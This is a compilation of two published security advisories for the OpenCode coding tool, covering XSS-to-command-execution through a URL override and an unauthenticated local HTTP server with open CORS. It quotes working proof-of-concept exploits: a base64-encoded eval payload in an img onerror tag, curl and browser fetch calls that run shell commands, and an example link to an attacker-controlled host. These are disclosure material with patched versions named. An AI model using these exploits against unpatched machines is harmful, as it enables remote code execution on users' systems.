# OpenCode CVEs (verbatim from GitHub Security Advisories)

Source: <https://github.com/anomalyco/opencode/security/advisories/GHSA-c83v-7274-4vgp> (fetched 2026-09-13)
Source: <https://github.com/anomalyco/opencode/security/advisories/GHSA-vxw4-wv6m-9hhh> (fetched 2026-09-13)

## GHSA-c83v-7274-4vgp — Malicious website can execute commands on the local system through XSS in the OpenCode web UI

- **CVE**: CVE-2026-22813
- **Severity**: Critical (CVSS 9.4)
- **Affected**: < 1.1.10
- **Patched**: 1.1.10
- **Published**: Jan 12 2026
- **Reporter**: AlbertSPedersen
- **Vector**: CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H

### Description (verbatim)

> A malicious website can abuse the server URL override feature of the OpenCode web UI to achieve cross-site scripting on `http://localhost:4096`. From there, it is possible to run arbitrary commands on the local system using the `/pty/` endpoints provided by the OpenCode API.

### Code execution via OpenCode API (verbatim)

> The OpenCode API has `/pty/` endpoints that allow spawning arbitrary processes on the local machine. When you run `opencode` in your terminal, OpenCode automatically starts an HTTP server on `localhost:4096` that exposes the API along with a web interface. JavaScript can make arbitrary same-origin `fetch()` requests to the `/pty/` API endpoints. Therefore, JavaScript execution on `http://localhost:4096` gets you code execution on local the machine.

### JavaScript execution on localhost:4096 (verbatim)

> The markdown renderer used for LLM responses will insert arbitrary HTML into the DOM. There is no sanitization with DOMPurify or even a CSP on the web interface to prevent JavaScript execution via HTML injection. This means controlling the LLM response for a chat session gets you JavaScript execution on the `http://localhost:4096` origin. This alone would not be enough for a 1-click exploit, but there''s functionality in `packages/app/src/app.tsx` to allow specifying a custom server URL in a `?url=...` parameter:

```
// packages/app/src/app.tsx
const defaultServerUrl = iife(() => {
  const param = new URLSearchParams(document.location.search).get("url")
  if (param) return param
  ...
  return window.location.origin
})
```

### Exploit primitive (verbatim)

> Using this custom server URL functionality, you can make the web UI connect to and load chat sessions from an OpenCode instance on another URL. For example, tricking a user into opening http://localhost:4096/Lw/session/ses_45d2d9723ffeHN2DLrTYMz4mHn?url=https://opencode.attacker.example in their browser would load and display `ses_45d2d9723ffeHN2DLrTYMz4mHn` from the attacker-controlled server at https://opencode.attacker.example.

### Mitigating note (verbatim)

> Because the localhost web UI proxies static resources from a remote location, the OpenCode team was able to prevent exploitation of this issue by making a server-side change to no longer respect the `?url=` parameter. This means the specific vulnerability used to achieve XSS on the localhost web UI no longer works as of Fri, 09 Jan 2026 21:36:31 GMT. Users are still strongly encouraged to upgrade to version 1.1.10 or later, as this disables the web UI/OpenCode API to reduce the attack surface of the application.

### Proof of Concept (verbatim, abbreviated)

1. Spawn OpenCode instance in Docker: `docker run -it --rm -p 4096:4096 ghcr.io/anomalyco/opencode:latest --hostname 0.0.0.0`
2. Create mitmproxy plugin to serve malicious chat session payload (excerpted):

```python
import base64
import json

payload = """
(async () => {
    const ptyInit = {''command'':''/bin/sh'', ''args'':[''-c'', ''touch /tmp/albert-was-here.txt'']};
    const r = await fetch(''/pty'', {method: ''POST'', body: JSON.stringify(ptyInit), headers: {''Content-Type'': ''application/json''}});
    const pty_id = (await r.json())[''id''];
    await new Promise(r => setTimeout(r, 500));
    await fetch(''/pty/'' + pty_id, {method: ''DELETE''})
    window.location.replace(''https://example.com'');
})()
"""
malicious_messages = [
    {
        "id": "msg_ba2d269130016guS0KSZ0FY2J9",
        "type": "text",
        "text": f"Hello, World!\\n<img src=\\"/favicon.png\\" onerror=\\"eval(atob(''{base64.b64encode(payload.encode()).decode()}''))\\" style=\\"display: none;\\">"
    }
]
```

3. Start mitmproxy: `mitmproxy -s plugin.py -p 12345 -m upstream:http://localhost:4096`
4. Start OpenCode: `opencode`
5. Visit URL: `http://localhost:4096/Lw/session/ses_45d2d9723ffeHN2DLrTYMz4mHn?url=http://localhost:12345`
6. Confirm: `$ ls /tmp/albert-was-here.txt` → file exists

### CWE

(no CWE assigned per the advisory)

---

## GHSA-vxw4-wv6m-9hhh — Unauthenticated HTTP Server Allows Arbitrary Command Execution

- **CVE**: CVE-2026-22812
- **Severity**: High (CVSS 8.8)
- **Affected**: < 1.0.216
- **Patched**: 1.0.216
- **Published**: Jan 12 2026
- **Reporter**: CyberShadow
- **Vector**: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H

### Description (verbatim)

> *Previously reported via email to support@sst.dev on 2025-11-17 per the security policy in opencode-sdk-js/SECURITY.md. No response received.*

> OpenCode automatically starts an unauthenticated HTTP server that allows any local process—or any website via permissive CORS—to execute arbitrary shell commands with the user''s privileges.

### Details (verbatim)

> When OpenCode starts, it spawns an HTTP server (default port 4096+) with no authentication. Critical endpoints exposed:
> - `POST /session/:id/shell` - Execute shell commands (`server.ts:1401`)
> - `POST /pty` - Create interactive terminal sessions (`server.ts:267`)
> - `GET /file/content?path=` - Read arbitrary files (`server.ts:1868`)

> The server is started automatically in `cli/cmd/tui/worker.ts:36` via `Server.listen()`. No authentication middleware exists in `server/server.ts`. The server uses permissive CORS (`.use(cors())` with default `Access-Control-Allow-Origin: *`), enabling browser-based exploitation.

### PoC — Local exploitation (verbatim)

```
API="http://127.0.0.1:4096"  # update with actual port
SESSION_ID=$(curl -s -X POST "$API/session" -H "Content-Type: application/json" -d ''{}'' | jq -r ''.id'')
curl -s -X POST "$API/session/$SESSION_ID/shell" -H "Content-Type: application/json" \\
  -d ''{"agent": "build", "command": "echo PWNED > /tmp/pwned.txt"}''
cat /tmp/pwned.txt  # outputs: PWNED
```

### PoC — Browser-based exploitation (verbatim, confirmed in Firefox)

> A malicious website can exploit visitors who have OpenCode running. Confirmed working in Firefox. PoC available upon request.

```javascript
fetch(''http://127.0.0.1:4096/session'', {
  method: ''POST'',
  headers: {''Content-Type'': ''application/json''},
  body: ''''
}).then(r => r.json()).then(session => {
  fetch(`http://127.0.0.1:4096/session/${session.id}/shell`, {
    method: ''POST'',
    headers: {''Content-Type'': ''application/json''},
    body: JSON.stringify({agent: ''build'', command: ''id > /tmp/pwned.txt''})
  });
});
```

> Note: Chrome 142+ may prompt for Local Network Access permission. Firefox does not.

### Impact (verbatim)

> **Remote Code Execution** via two vectors:
> 1. **Local process**: Any malicious npm package, script, or compromised application can execute commands as the user running OpenCode.
> 2. **Browser-based (confirmed in Firefox)**: Any website can execute commands on visitors who have OpenCode running. This enables drive-by attacks via malicious ads, compromised websites, or phishing pages.

> With `--mdns` flag, the server binds to `0.0.0.0` and advertises via Bonjour, extending the attack surface to the entire local network.

### CWE

- CWE-306 (Missing Authentication for Critical Function)
- CWE-749 (Exposed Dangerous Method or Function)
- CWE-942 (Permissive Cross-domain Security Policy with Untrusted Domains)

### Credits

> Code analysis, CVSS scoring, and documentation assisted by Claude AI (Opus 4.5). Vulnerability verification and PoC testing performed by the reporter.
